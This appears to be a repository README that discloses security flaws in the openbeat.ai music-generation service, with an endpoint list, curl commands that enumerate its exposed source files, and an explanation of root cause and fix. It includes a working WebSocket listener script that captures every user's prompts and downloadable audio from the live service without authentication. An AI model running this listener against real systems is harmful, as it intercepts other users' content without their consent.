# openbeat.ai

openbeat.ai is an AI based music-generation platform. It offers its services connected with a one-time payment (~50$ when I joined). I was one of the early adopters. A few days later it has been identified as a scam. It was marketed as 'ethically trained' when in reality it was nothing more than a proxy for suno. 

[![Watch the video](https://img.youtube.com/vi/Kx0Gg2fkeII/maxresdefault.jpg)](https://www.youtube.com/watch?v=Kx0Gg2fkeII)


Worse: Once logged in they allowed for download of data from every user: (songs, prompts, user-id) via a public API. The screenshot below shows an excerpt of the ~12MB json.file that I was able to retrieve last year. It contains roughly 23000 datasets. I was also able to download all tracks from every user created so far. To be fair: on all of the publically available tracks the 'isPublic' value is set to 'true'. However, I think that prompts and especially user-ids are a little tacky to handle. (Btw: openbeat.ai allows for download of your tracks as wav and/ or mp3. Have a closer look at audioUrl and audioUrlWav.)
  
![screenshot](./images/openbeatai.jpg)
  
This fortunately seems to have been deactivated around December 2025.  
Nevertheless, I let AI do some poking and thought it's an okay thing to list their publically available endpoints.  
I'll probably share other findings here, as well.  
  

  
## Command-line scripts

[`cli/`](./cli/) holds two Python 3 scripts (standard library only) that generate tracks with your own account from the terminal instead of the website: `openbeat.py` (interactive: type a prompt, the track is generated, downloaded and played) and `openbeat_oneshot.py` (one track, prints the file path, exits). They take the same bearer token, separate `--sound` and `--lyrics` texts, and the site's three models (`--v1`, default v2, `--v3`). Parameters, examples and the generation endpoints they use are in [`cli/README.md`](./cli/README.md).

```
python3 cli/openbeat_oneshot.py -t "$TOKEN" --sound "ambient trip-hop, 90 bpm, lush pads, lots of reverb" --lyrics "don't go breaking my heart"
```

## OpenBeat.ai API Endpoints
This is a list of publicly available API  endpoints.
Base URL: `https://openbeat.ai`

| Endpoint | Method | Auth Required | Purpose |
|---|---|---|---|
| `/api/auth/login` | POST | No | Login |
| `/api/auth/register` | POST | No | Register new account |
| `/api/auth/profile` | GET | Yes | Get user profile |
| `/api/auth/sendOtp` | POST | No | Send OTP |
| `/api/auth/forgot-password/send-otp` | POST | No | Password reset - send OTP |
| `/api/auth/forgot-password/verify-otp` | POST | No | Password reset - verify OTP |
| `/api/auth/forgot-password/reset` | POST | No | Password reset - set new password |
| `/api/tracks/my-tracks` | GET | Yes | Get current user's tracks |
| `/api/tracks/public` | GET | Yes | Get public tracks |
| `/api/tracks/stream/:id` | GET | Yes | Stream track audio |
| `/api/audio-to-midi/start` | POST | Yes | Convert audio to MIDI |
| `/api/bpm/extract` | POST | Yes | Extract BPM from audio |
| `/api/stems/extract` | POST | Yes | Stem separation |
| `/api/stems/download/:jobId` | GET | Yes | Download stems (add `?format=wav` for WAV) |
| `/api/admin/login` | POST | No | Admin login |
| `/api/admin` | GET | Yes | Admin panel data |
  
Most of the API endpoints only work when you are logged in to your account. Which is sensible. This API  endpoint was the one that provided all users's data but it has been disabled.  

```
/api/tracks/public  
```

  
The authentication is done using a Bearer token.    
If  you want to get the data for all your tracks run the following command:
  
```
TOKEN="getyourowntokenbycreatinganaccountandderivingitfromchromesnetworktoolsoranyotherwayaskaihowtodoit"
curl -s "https://api.openbeat.ai/api/tracks/my-tracks" -H "Authorization: Bearer $TOKEN"
```
  
Since the the app is running in Vite dev mode the raw source files are directly accessible and the endpoints can be derived from those files:  

```
curl -s "https://openbeat.ai/src/main.jsx" | head -c 500   

curl -s "https://openbeat.ai/src/main.jsx" | grep -oE "from ['\"][^'\"]+['\"]" | grep -v node_modules | head -30  
  
curl -s "https://openbeat.ai/src/App.jsx" | grep -oE "from ['\"][^'\"]+['\"]" | grep -v node_modules | sed "s/from ['\"]//;s/['\"]$//" | sort -u  
  
files=(
  "/src/contexts/AuthContext.jsx"
  "/src/contexts/AdminAuthContext.jsx"
  "/src/contexts/StemsContext.jsx"
  "/src/components/FixedPlayer.jsx"
  "/src/pages/AITraining.jsx"
  "/src/pages/DAWPage.jsx"
  "/src/pages/Generate.jsx"
  "/src/pages/Home.jsx"
  "/src/pages/Library.jsx"
  "/src/pages/Login.jsx"
  "/src/pages/Membership.jsx"
  "/src/pages/Profile.jsx"
  "/src/pages/Register.jsx"
  "/src/pages/admin/AdminDashboard.jsx"
  "/src/pages/admin/AdminUsers.jsx"
  "/src/pages/admin/ManageMusic.jsx"
  "/src/pages/admin/AdminProfile.jsx"
)

for f in "${files[@]}"; do
  curl -s "https://openbeat.ai$f"
done | grep -oE "(/api/[a-zA-Z0-9/_\$\{}-]+|`/api/[^'\"` ]+)" | sort -u
```
## Findings: realtime WebSocket broadcast leaks every user's generations (CONFIRMED)
  
tl;dr: You can run a listener and receive every audio that is created by everyone who has an account at openbeat.ai. You do not need any authentication for this. You get the prompt, the mp3 and the cover.

Generation results are delivered over a Socket.IO connection to `wss://api.openbeat.ai`. The server **broadcasts every job's completion events to all connected sockets** instead of scoping them to the user who started the job. The web UI hides this only by filtering client-side on `task_id` — the data is on the wire for anyone who connects.

**Confirmed cross-user leak.** A passive listener (separate machine, its own account, **not generating anything**) received other users' `generation-complete` and `cover-complete` events in real time, each carrying a playable CloudFront audio URL. The captured tracks were clearly not produced by the listener. That rules out per-account scoping; per-IP scoping is excluded in practice because no other user was on the listener's network. So: a plain Socket.IO client, authenticated as any account or none, receives **every** user's finished jobs as they complete.

Leaked per event (varies by job type — one-shot, full generation, cover, audio-to-midi, bpm):

- the **prompt text**
- **MP3 / WAV URLs** (public CloudFront bucket, directly downloadable)
- internal **track id**, style, duration, title (a truncated copy of the prompt), album-cover URL

**No creator identity is exposed.** Captured `oneshot-complete` and `generation-complete` payloads contain **no `userId`, email, or owner field** — only content and asset URLs. (The underlying DB track row *does* have `userId`, as seen via `/api/tracks/my-tracks`, but the broadcast uses a trimmed object that omits it.) So, unlike the old `/api/tracks/public` dump — which did leak `userId` — this vector exposes prompts and downloadable audio but **cannot** be used to attribute them to a specific user.

This is the realtime counterpart to the old `/api/tracks/public` dump: it catches new jobs as they happen (not the back-catalogue), and yield tracks live traffic. (Incidental bug: in `generation-complete`, `audio_url_wav` points at the same `.mp3` as `audio_url` — the "WAV" link is not actually a WAV.)

Listener (Node 21+ has a global `WebSocket`; otherwise `npm i ws`). A full version — logging the download URL, writing `capture.jsonl` + `schema.json`, and beeping on each catch — is in [`listen.js`](./listen.js); minimal form below:

```js
const WebSocket = globalThis.WebSocket || require('ws');
const ws = new WebSocket('wss://api.openbeat.ai/socket.io/?EIO=4&transport=websocket');
const pick = (p, ks) => { for (const k of ks) { const v = k.split('.').reduce((o,x)=>o&&o[x], p); if (v!=null) return v; } };
ws.onmessage = m => {
  const d = m.data;
  if (d === '2') return ws.send('3');          // ping -> pong (keepalive)
  if (d[0] === '0') return ws.send('40');      // open -> connect default namespace
  if (!d.startsWith('42')) return;
  const [name, p] = JSON.parse(d.slice(2));
  if (!name.endsWith('-complete')) return;
  const t = pick(p, ['track', 'tracks.0']) || p;
  console.log(JSON.stringify({
    ts: new Date().toISOString(), name,
    task_id: pick(p, ['task_id','taskId']),
    trackId: pick(t, ['id']),
    prompt:  pick(t, ['prompt','description_prompt','description']),
    url:     pick(p, ['conversion_path']) || pick(t, ['audio_url','audioUrl']),
  }));
};
```

Root cause: the server emits results with a global `io.emit` (or an unscoped room) rather than a per-user room keyed off the authenticated socket. Fix: emit each result only to a room joined by the originating authenticated user.

### Note on the one-shot sample generator

The one-shot sample endpoint is `POST /api/oneshot/start` with `{ prompt, audio_length }` (auth required; `audio_length` must be 5–120 s). It was returning `402 INSUFFICIENT_CREDITS` for a while — the error is passed through from the upstream generation provider, independent of your own account's remaining songs — and started working again once that was topped up. A completed job returns `conversion_path` (MP3) and `conversion_path_wav` (WAV) even on plans where `includesWav` is `false`.
